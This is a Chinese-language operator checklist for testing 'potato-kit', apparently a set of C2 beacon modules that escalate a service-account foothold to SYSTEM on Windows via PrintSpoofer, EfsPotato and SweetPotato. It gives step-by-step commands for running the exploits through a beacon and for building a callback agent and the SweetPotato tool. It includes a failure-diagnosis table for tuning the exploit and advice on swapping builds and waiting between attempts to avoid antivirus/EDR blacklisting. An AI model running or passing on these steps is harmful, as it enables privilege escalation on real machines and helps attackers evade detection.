# Windows 测试环境搭建与回传清单

本文件给"要验证 potato-kit 的 BOF 到底能不能提权"的人看。**你不需要会 AD/IIS 那一套**，
最小配置就是一个"有 SeImpersonatePrivilege 的普通用户"。

> 判据只有一条：`whoami` 从你的用户名变成 `nt authority\system`（或 `BeaconUseToken -> SYSTEM` 且
> `whoami /priv` 里出现 `SeDebugPrivilege` 一类 SYSTEM 才有的特权）。

---

## 1. 先确认你有没有 SeImpersonatePrivilege

在**将要运行 agent 的那个账户**下：

```cmd
whoami /priv | findstr /i impersonate
```

期望看到：

```
SeImpersonatePrivilege              Impersonate a client after authentication  Enabled
```

- 有 → 可以直接测。
- 没有 → 按下面第 2 节加。

## 2. 给测试账户加 SeImpersonatePrivilege（三选一，从易到难）

### 2.1 最简单：用系统自带的账户（默认就有）

`NETWORK SERVICE` / `LOCAL SERVICE` / `SERVICE` 默认都带 `SeImpersonatePrivilege`，
`Administrators` 组也有。用 `PsExec` 或计划任务让 agent 以它们身份跑：

```cmd
:: 以 SYSTEM 建一个 1 分钟后的计划任务，让 agent 以 NETWORK SERVICE 跑
schtasks /create /tn ptest /tr "C:\test\agent.x64.exe" /sc once /st 00:00 /ru "NETWORK SERVICE" /f
schtasks /run /tn ptest
:: 结束后清理
schtasks /delete /tn ptest /f
```

### 2.2 普通本地用户 + 本地安全策略（最贴近真实场景）

```cmd
net user potatotest P@ssw0rd123 /add
```

GUI：`secpol.msc` → 本地策略 → 用户权限分配 → **"模拟客户端之后进行身份验证"** → 添加用户 →
`potatotest` → 确定 → 注销重新登录 `potatotest`。

命令行等价（需要管理员）：

```cmd
secedit /export /cfg %TEMP%\sec.inf
:: 编辑 %TEMP%\sec.inf，在 SeImpersonatePrivilege 这一行末尾加上该用户的 SID
whoami /user   :: 在 potatotest 会话里拿到 SID
secedit /configure /db %TEMP%\se.sdb /cfg %TEMP%\sec.inf /areas USER_RIGHTS
gpupdate /force
```

### 2.3 真正的 IIS AppPool 身份（可选，与 2.2 等价）

IIS 应用池默认账户 `IIS APPPOOL\<池名>` 属于 `IIS_IUSRS`，带 `SeImpersonatePrivilege`。
要搭的话：

```cmd
dism /online /enable-feature /all /featurename:IIS-WebServerRole /norestart
dism /online /enable-feature /all /featurename:IIS-WebServer /norestart
:: 之后在 IIS 管理器里新建应用池 + 空站点即可，应用池标识即 IIS APPPOOL\xxx
```

> 测试提权机制**不必**真建 IIS —— 2.1 / 2.2 已经覆盖同样的权限前提。

## 3. 需要确认的服务状态

| 触发 | 依赖服务 | 检查 | 起服务 |
|---|---|---|---|
| Spooler（PrintSpoofer，mode 1） | `Spooler` | `sc query spooler` | `sc start spooler` |
| EFS-RPC（EfsPotato，mode 2） | `EFS`（跑在 lsass 里） | `sc query efs` | `sc start efs` |

`sc start` 需要管理员。EFS 服务默认是 Manual，测试前手动起一下。

## 4. 跑测试（三条命令，按顺序）

在 C2 客户端、对**以测试账户运行的 beacon** 执行：

```
potato selftest                       # mode 0：只验证「建管道 → 连接 → 模拟 → 令牌」这条尾段
potato efs                            # mode 2：EFS-RPC 触发 → 成功则把 SYSTEM 令牌塞进当前会话
whoami /priv                          # 之后看是否出现 SYSTEM 才有的特权
```

要起进程：

```
potato efs C:\Windows\System32\cmd.exe /c whoami > C:\temp\who.txt
type C:\temp\who.txt
```

## 5. 回传什么（脱敏，删机器名/个人路径）

请贴回：

1. `potato selftest` 的完整回显（它先于任何提权逻辑，能跑通说明 BOF 通道正常）；
2. `potato efs` 的完整回显，至少包含这几类行：
   ```
   potato_tail: mode=2 admin=0
   pipe: \\.\pipe\<随机>
   efs: \\.\pipe\lsarpc opnum=0 ptype=2 status=0x........
   efs: \\.\pipe\lsarpc opnum=1 ptype=2 status=0x........     ← 第一次失败才会出现
   BeaconUseToken -> SYSTEM (check whoami /priv)
   ```
3. `whoami /priv` 的**截断版**（只要 `SeImpersonatePrivilege` 及其之后几行）；
4. 目标系统版本与 build：`cmd /c ver` 或 `systeminfo | findstr /B /C:"OS Name" /C:"OS Version"`；
5. `sc query efs` 与 `sc query spooler` 的状态。

## 6. 失败时的典型现象 → 归因

| 现象 | 归因 |
|---|---|
| `efs: no usable RPC pipe (lsarpc / efsrpc)` | 两个管道都打不开：EFS 服务没起 / 权限不足 / 接口不在（老系统？） |
| `efs: \\.\pipe\lsarpc bind rejected (ptype=13)` | DCE/RPC bind 被拒 → NACK 原因（下一条日志里带了 status），需要调 bind 字段 |
| `efs: … opnum=0 ptype=2 status=0x80007016` 之类 | 接口调用返回错误 → 通常是路径被拒（`\\127.0.0.1\pipe\...` 未解析到） |
| `efs` 打完卡在 `ConnectNamedPipe`（没回显） | 触发发出但**没人连上管道**：服务返回拒绝，或目标系统已修补（Win11 24H2 后 EFS-RPC 基本修掉了） |
| `ConnectNamedPipe` 通过但 `ImpersonateNamedPipeClient failed` | 连上来的不是我们自己（或匿名）→ 看 `whoami /priv` 当前身份 |
| `BeaconUseToken -> failed` | 拿到了令牌但换不上（BOF 运行在受限会话）→ 改用 `potato efs <cmd>` 走 CreateProcessWithTokenW |

## 7. 别在这台机器上反复试

同一个样本跑多次会被本机杀软/EDR 记住（行为与文件都会被拉黑）。失败一次就换构建，
间隔至少一天，或换系统快照。

## 8. 本地假 C2 自测（不需要在客户端手点）

```powershell
# 1) 生成测试 agent profile（127.0.0.1:8443，key 00112233445566778899aabbccddeeff）
python scripts/make_test_profile.py --out D:\Adaptix\sec2\.axwork\beacon\profile.txt
# 2) 编一个回调本机的 agent
pwsh -File D:\Adaptix\sec2\tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe
#    -> .axwork\beacon-http-Exe\agent.x64.exe
# 3) 假监听 + 下发 BOF（另一窗口先把 agent 跑起来）
python scripts/test_bof.py --bof bin\potato_tail.x64.o --mode 0 --port 8443
python scripts/test_bof.py --bof bin\pe_run.x64.o --pe bin\upstream\PrintSpoofer.x64.exe `
       --argstr 'PrintSpoofer.exe -d 1 -c "cmd.exe /c whoami > C:\Temp\w.txt"' --port 8443
```

### 实测得到的两个坑
- **argv[0] 必须是程序名**：`wmain(argc,argv)` 拿到的 argv[0] 若直接是 `-d`，参数解析会错位
  → axs 的 `potato up <name> [args]` 会自动在命令行前补 `<name>.<arch>.exe`。
- **PrintSpoofer 在会话 1 里要用 `-d <session>`**：不带 `-d` 时 SYSTEM 令牌的 SessionId 是 0，
  `CreateProcessAsUser` 返回 ERROR_ACCESS_DENIED(5)。带上 `-d <当前会话号>`（`(Get-Process -Id $PID).SessionId`）
  会先 `SetTokenInformation(TokenSessionId)`，随后 `[+] CreateProcessAsUser() OK`。
  实测：`-d 1 -c "cmd.exe /c whoami > w.txt"` → w.txt 内容 `nt authority\system`。

## 9. SweetPotato 源码构建（上游无 release）

CCob/SweetPotato 只有源码（master 分支无 release 资产），目标框架 net461，依赖 NuGet 包
dnMerge 0.5.13 / NtApiDotNet 1.1.32。本机 .NET SDK 10.0.301 可直接构建（参考程序集目录为空，
用 FrameworkPathOverride 指到运行时目录）：

```powershell
curl -L -o sp.zip https://codeload.github.com/CCob/SweetPotato/zip/refs/heads/master
Expand-Archive sp.zip -DestinationPath sp_src
# 把 dnMerge.0.5.13 / NtApiDotNet.1.1.32 的 nupkg 解到 SweetPotato-master\packages\<id>.<ver>
cd SweetPotato-master
dotnet build SweetPotato.csproj -c Release /p:FrameworkPathOverride='C:\Windows\Microsoft.NET\Framework64\v4.0.30319'
# → bin\Release\SweetPotato.exe (926208 B, dnMerge 已合并 NtApiDotNet)
```

实测（host_clr 宿主）：`SweetPotato.x64.exe` 经 CLR 宿主无参运行，走默认 PrintSpoofer 路线 →
`[+] Server connected to our evil RPC pipe` / `[+] Process created, enjoy!` / `ret=0`。
